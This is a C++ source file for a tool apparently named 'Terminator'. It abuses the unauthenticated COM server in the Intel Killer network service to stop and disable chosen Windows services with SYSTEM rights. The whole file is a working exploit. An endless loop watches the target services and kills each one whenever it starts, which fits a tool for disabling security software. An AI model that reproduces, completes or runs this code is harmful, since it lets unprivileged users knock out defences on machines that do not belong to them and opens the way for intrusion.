#include <Windows.h>
#include <winsvc.h>
#include <objidl.h>
#include <oleauto.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

namespace {
    // Intel Killer NIC, WFP driver KfeCo11X64.sys: the kill primitive is not an IOCTL.
    // KillerNetworkService.exe (NT AUTHORITY\SYSTEM) hosts an out-of-proc COM server
    // with NO privilege checks on the caller; its "Boost Mode" applies stored service
    // states as SYSTEM, so a non-privileged user can stop/disable any service.
    //
    // Same COM server / same interfaces as KfeCo10X64 - only the WFP driver binary
    // differs by build, so the PoC applies verbatim.
    //
    // Public PoC (COM IDL + PowerShell scripts):
    //   https://zwclose.github.io/2023/04/18/killer2.html
    //   https://github.com/zwclose/KillerVuln2 (KillerNetworkService.idl, Services.ps1)
    //
    // Kill sequence (verbatim from the PoC):
    //   CoCreateInstance({7972960B-C3EE-4794-B28B-75F9D36760E6})  // coclass BandwidthControlManager
    //   IBandwidthControlManager::Initialize(5, 0, 0, "", "")    // major 5 = vulnerable, 6.0 = patched
    //   IBandwidthControlManager::GetFactoryManager()            // -> IFactoryManager
    //   IFactoryManager::GetGroupBoostManager()                  // -> IGroupBoostManager
    //   IGroupBoostManager::SetBoostedGroupCategoryActionList("UserDefined",
    //       SAFEARRAY(BSTR) serviceNames[], SAFEARRAY(long) startTypes[],
    //       SAFEARRAY(long) states[], SAFEARRAY(BOOL) waits[])
    //   IGroupBoostManager::GroupBoostEnabledState = 1           // GROUPBOOSTSTATE_MANUAL_ON
    //
    // startType: 2 = SERVICE_AUTO_START, 4 = SERVICE_DISABLED
    // state:     1 = stopped,           2 = running
    static const CLSID CLSID_BandwidthControlManager =
        { 0x7972960b, 0xc3ee, 0x4794, { 0xb2, 0x8b, 0x75, 0xf9, 0xd3, 0x67, 0x60, 0xe6 } };

    // ---- COM through dynamic loading (MinGW g++ does not auto-link ole32/oleaut32,
    //      and does not honor #pragma comment(lib,...)) ----
    static const GUID IID_IDispatch_L =
        { 0x00020400, 0x0000, 0x0000, { 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 } };
    static const GUID IID_NULL_L =
        { 0x00000000, 0x0000, 0x0000, { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01 } };

    struct ComFuncs {
        HRESULT (WINAPI *CoInitializeEx)(LPVOID, DWORD);
        HRESULT (WINAPI *CoCreateInstance)(REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID*);
        void    (WINAPI *CoUninitialize)(void);
        BSTR    (WINAPI *SysAllocString)(LPCWSTR);
        void    (WINAPI *SysFreeString)(BSTR);
        void    (WINAPI *VariantClear)(VARIANT*);
        SAFEARRAY* (WINAPI *SafeArrayCreate)(VARTYPE, int, const SAFEARRAYBOUND*);
        HRESULT (WINAPI *SafeArrayDestroy)(SAFEARRAY*);
    };
    static ComFuncs C;

    static bool LoadCom() {
        HMODULE ole32  = GetModuleHandleA("ole32.dll");
        HMODULE oleaut = GetModuleHandleA("oleaut32.dll");
        if (!ole32)  ole32  = LoadLibraryA("ole32.dll");
        if (!oleaut) oleaut = LoadLibraryA("oleaut32.dll");
        if (!ole32 || !oleaut) return false;
        C.CoInitializeEx   = (decltype(C.CoInitializeEx))(void*)GetProcAddress(ole32,  "CoInitializeEx");
        C.CoCreateInstance = (decltype(C.CoCreateInstance))(void*)GetProcAddress(ole32, "CoCreateInstance");
        C.CoUninitialize   = (decltype(C.CoUninitialize))(void*)GetProcAddress(ole32,  "CoUninitialize");
        C.SysAllocString   = (decltype(C.SysAllocString))(void*)GetProcAddress(oleaut, "SysAllocString");
        C.SysFreeString    = (decltype(C.SysFreeString))(void*)GetProcAddress(oleaut, "SysFreeString");
        C.VariantClear     = (decltype(C.VariantClear))(void*)GetProcAddress(oleaut, "VariantClear");
        C.SafeArrayCreate  = (decltype(C.SafeArrayCreate))(void*)GetProcAddress(oleaut, "SafeArrayCreate");
        C.SafeArrayDestroy = (decltype(C.SafeArrayDestroy))(void*)GetProcAddress(oleaut, "SafeArrayDestroy");
        return C.CoInitializeEx && C.CoCreateInstance && C.CoUninitialize &&
               C.SysAllocString && C.SysFreeString && C.VariantClear &&
               C.SafeArrayCreate && C.SafeArrayDestroy;
    }

    constexpr long KILLER_VERSION_MAJOR   = 5;
    constexpr long SERVICE_START_DISABLED = 4;
    constexpr long SERVICE_STATE_STOPPED  = 1;
    const wchar_t* const CATEGORY = L"UserDefined";

    std::wstring ToWide(const std::string& s) {
        if (s.empty()) return std::wstring();
        int n = MultiByteToWideChar(CP_ACP, 0, s.c_str(), (int)s.size(), nullptr, 0);
        std::wstring w((size_t)n, L'\0');
        MultiByteToWideChar(CP_ACP, 0, s.c_str(), (int)s.size(), &w[0], n);
        return w;
    }

    // 0 = service not found, 1 = not running, 2 = running
    int ServiceState(const std::string& nameA) {
        std::wstring name = ToWide(nameA);
        if (name.empty()) return 0;
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
        if (!scm) return 0;
        SC_HANDLE svc = OpenServiceW(scm, name.c_str(), SERVICE_QUERY_STATUS);
        CloseServiceHandle(scm);
        if (!svc) return 0;
        SERVICE_STATUS st{};
        int res = 0;
        if (QueryServiceStatus(svc, &st))
            res = (st.dwCurrentState == SERVICE_RUNNING) ? 2 : 1;
        CloseServiceHandle(svc);
        return res;
    }

    // Call a dual-interface method by name. The dispid is resolved via
    // GetIDsOfNames (robust on x64, where the "BSTR as dispid" trick is not reliable).
    HRESULT ComInvoke(IDispatch* p, const wchar_t* name, VARIANT* args, UINT nArgs, VARIANT* result) {
        BSTR bName = C.SysAllocString(name);
        if (!bName) return E_OUTOFMEMORY;
        DISPID dispid = 0;
        HRESULT hr = p->GetIDsOfNames(IID_NULL_L, &bName, 1, LOCALE_USER_DEFAULT, &dispid);
        if (SUCCEEDED(hr)) {
            DISPPARAMS dp{};
            dp.cArgs = nArgs;
            dp.cNamedArgs = 0;
            dp.rgdispidNamedArgs = nullptr;
            dp.rgvarg = args;
            VARIANT tmp{};
            hr = p->Invoke(dispid, IID_NULL_L, LOCALE_USER_DEFAULT, DISPATCH_METHOD,
                           &dp, result ? result : &tmp, nullptr, nullptr);
        }
        C.SysFreeString(bName);
        return hr;
    }

    // Set a dual-interface property (propput): value first, then the BSTR property name.
    HRESULT ComPropSet(IDispatch* p, const wchar_t* name, LONG val) {
        BSTR bName = C.SysAllocString(name);
        if (!bName) return E_OUTOFMEMORY;
        DISPID dispid = 0;
        HRESULT hr = p->GetIDsOfNames(IID_NULL_L, &bName, 1, LOCALE_USER_DEFAULT, &dispid);
        if (SUCCEEDED(hr)) {
            VARIANT args[2];
            args[0].vt = VT_I4;
            args[0].lVal = val;
            args[1].vt = VT_BSTR;
            args[1].bstrVal = bName;
            DISPPARAMS dp{};
            dp.cArgs = 2;
            dp.cNamedArgs = 0;
            dp.rgdispidNamedArgs = nullptr;
            dp.rgvarg = args;
            hr = p->Invoke(dispid, IID_NULL_L, LOCALE_USER_DEFAULT, DISPATCH_PROPERTYPUT,
                           &dp, nullptr, nullptr, nullptr);
        }
        C.SysFreeString(bName);
        return hr;
    }

    // GetFactoryManager()/GetGroupBoostManager() return IDispatch (VT_DISPATCH retval).
    IDispatch* GetSubDispatch(IDispatch* p, const wchar_t* name) {
        VARIANT res{};
        HRESULT hr = ComInvoke(p, name, nullptr, 0, &res);
        if (FAILED(hr)) return nullptr;
        if (res.vt != VT_DISPATCH || !res.pdispVal) {
            C.VariantClear(&res);
            return nullptr;
        }
        IDispatch* out = nullptr;
        res.pdispVal->QueryInterface(IID_IDispatch_L, (void**)&out);
        C.VariantClear(&res);
        return out;
    }

    SAFEARRAY* MakeSafeBstrs(const std::vector<std::wstring>& v) {
        SAFEARRAYBOUND bd{};
        bd.lLbound = 0;
        bd.cElements = (ULONG)v.size();
        SAFEARRAY* sa = C.SafeArrayCreate(VT_BSTR, 1, &bd);
        for (ULONG i = 0; sa && i < bd.cElements; ++i)
            ((BSTR*)sa->pvData)[i] = C.SysAllocString(v[i].c_str());
        return sa;
    }

    SAFEARRAY* MakeSafeLongs(const std::vector<long>& v) {
        SAFEARRAYBOUND bd{};
        bd.lLbound = 0;
        bd.cElements = (ULONG)v.size();
        SAFEARRAY* sa = C.SafeArrayCreate(VT_I4, 1, &bd);
        for (ULONG i = 0; sa && i < bd.cElements; ++i)
            ((LONG*)sa->pvData)[i] = v[i];
        return sa;
    }

    SAFEARRAY* MakeSafeBools(const std::vector<VARIANT_BOOL>& v) {
        SAFEARRAYBOUND bd{};
        bd.lLbound = 0;
        bd.cElements = (ULONG)v.size();
        SAFEARRAY* sa = C.SafeArrayCreate(VT_BOOL, 1, &bd);
        for (ULONG i = 0; sa && i < bd.cElements; ++i)
            ((VARIANT_BOOL*)sa->pvData)[i] = v[i];
        return sa;
    }

    void DestroySafeArray(SAFEARRAY* sa) {
        if (sa) C.SafeArrayDestroy(sa);
    }
}

void Terminator::ProcessKill(const std::vector<std::string>& serviceNames) {
    if (serviceNames.empty()) return;

    if (!LoadCom()) {
        printf("[-] Failed to load COM (ole32/oleaut32). Error: %lu\n", GetLastError());
        return;
    }

    HRESULT hr = C.CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hr)) {
        printf("[-] CoInitializeEx failed. Error: %lu\n", GetLastError());
        return;
    }

    IDispatch* pBcm = nullptr;
    hr = C.CoCreateInstance(CLSID_BandwidthControlManager, nullptr, CLSCTX_ALL,
                            IID_IDispatch_L, (void**)&pBcm);
    if (FAILED(hr) || !pBcm) {
        printf("[-] CoCreateInstance failed (hr=0x%08lX). "
               "KillerNetworkService.exe COM server is not registered or not running.\n",
               (unsigned long)hr);
        C.CoUninitialize();
        return;
    }

    // IBandwidthControlManager::Initialize(5, 0, 0, "", "") - mandatory step;
    // 0x80010110 = version mismatch (Killer suite quietly patched, server expects 6.0).
    {
        BSTR tok1 = C.SysAllocString(L"");
        BSTR tok2 = C.SysAllocString(L"");
        VARIANT a[5] = {};
        a[0].vt = VT_I4; a[0].lVal = KILLER_VERSION_MAJOR;
        a[1].vt = VT_I4; a[1].lVal = 0;
        a[2].vt = VT_I4; a[2].lVal = 0;
        a[3].vt = VT_BSTR; a[3].bstrVal = tok1;
        a[4].vt = VT_BSTR; a[4].bstrVal = tok2;
        hr = ComInvoke(pBcm, L"Initialize", a, 5, nullptr);
        C.SysFreeString(tok1);
        C.SysFreeString(tok2);
        if (FAILED(hr)) {
            printf("[-] IBandwidthControlManager::Initialize(5,0,0,\"\",\"\") failed (hr=0x%08lX).\n",
                   (unsigned long)hr);
            if (hr == (HRESULT)0x80010110)
                printf("    Version mismatch: this Killer suite build is patched (server expects major 6).\n");
            pBcm->Release();
            C.CoUninitialize();
            return;
        }
    }

    IDispatch* pFactory = GetSubDispatch(pBcm, L"GetFactoryManager");
    pBcm->Release();
    if (!pFactory) {
        printf("[-] IBandwidthControlManager::GetFactoryManager() failed\n");
        C.CoUninitialize();
        return;
    }
    IDispatch* pBoost = GetSubDispatch(pFactory, L"GetGroupBoostManager");
    pFactory->Release();
    if (!pBoost) {
        printf("[-] IFactoryManager::GetGroupBoostManager() failed\n");
        C.CoUninitialize();
        return;
    }

    printf("[+] Connected to KillerNetworkService COM server. Monitoring for services...\n");
    for (const auto& s : serviceNames) {
        int st = ServiceState(s);
        if (st == 0)
            printf("[*] Service \"%s\" not found\n", s.c_str());
        else
            printf("[*] Service \"%s\" is %s\n", s.c_str(), st == 2 ? "running" : "stopped");
    }

    while (true) {
        // Kill primitive: for every running target service -> stop (+disable) via
        // IGroupBoostManager; KillerNetworkService applies the state as SYSTEM.
        std::vector<const std::string*> running;
        for (const auto& s : serviceNames)
            if (ServiceState(s) == 2)
                running.push_back(&s);
        if (running.empty()) {
            Sleep(300);
            continue;
        }

        std::string list;
        for (const auto* s : running) {
            if (!list.empty()) list += ", ";
            list += *s;
        }
        printf("[*] Service(s) %s running - stop + disable via IGroupBoostManager (applied as SYSTEM)...\n",
               list.c_str());

        std::vector<std::wstring> namesW;
        std::vector<long> starts;
        std::vector<long> states;
        std::vector<VARIANT_BOOL> waits;
        for (const auto* s : running) {
            namesW.push_back(ToWide(*s));
            starts.push_back(SERVICE_START_DISABLED);
            states.push_back(SERVICE_STATE_STOPPED);
            waits.push_back(VARIANT_FALSE);
        }

        SAFEARRAY* saNames  = MakeSafeBstrs(namesW);
        SAFEARRAY* saStarts = MakeSafeLongs(starts);
        SAFEARRAY* saStates = MakeSafeLongs(states);
        SAFEARRAY* saWaits  = MakeSafeBools(waits);
        BSTR bCat = C.SysAllocString(CATEGORY);

        if (!saNames || !saStarts || !saStates || !saWaits || !bCat) {
            printf("[-] Failed to build COM arrays\n");
        } else {
            VARIANT a[5] = {};
            a[0].vt = VT_BSTR;             a[0].bstrVal = bCat;
            a[1].vt = VT_ARRAY | VT_BSTR;  a[1].parray = saNames;
            a[2].vt = VT_ARRAY | VT_I4;    a[2].parray = saStarts;
            a[3].vt = VT_ARRAY | VT_I4;    a[3].parray = saStates;
            a[4].vt = VT_ARRAY | VT_BOOL;  a[4].parray = saWaits;
            hr = ComInvoke(pBoost, L"SetBoostedGroupCategoryActionList", a, 5, nullptr);
            if (FAILED(hr))
                printf("[-] SetBoostedGroupCategoryActionList failed (hr=0x%08lX)\n", (unsigned long)hr);
            else
                printf("[+] SetBoostedGroupCategoryActionList(\"UserDefined\", %s) OK\n", list.c_str());

            hr = ComPropSet(pBoost, L"GroupBoostEnabledState", 1); // GROUPBOOSTSTATE_MANUAL_ON
            if (FAILED(hr))
                printf("[-] GroupBoostEnabledState = 1 failed (hr=0x%08lX)\n", (unsigned long)hr);
            else
                printf("[+] GroupBoostEnabledState = 1: boost applied, services stopped + disabled\n");
        }

        C.SysFreeString(bCat);
        DestroySafeArray(saNames);
        DestroySafeArray(saStarts);
        DestroySafeArray(saStates);
        DestroySafeArray(saWaits);
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <service_name1> [service_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> serviceNames;
    for (int i = 2; i < argc; ++i) {
        serviceNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(serviceNames);
    return 0;
}
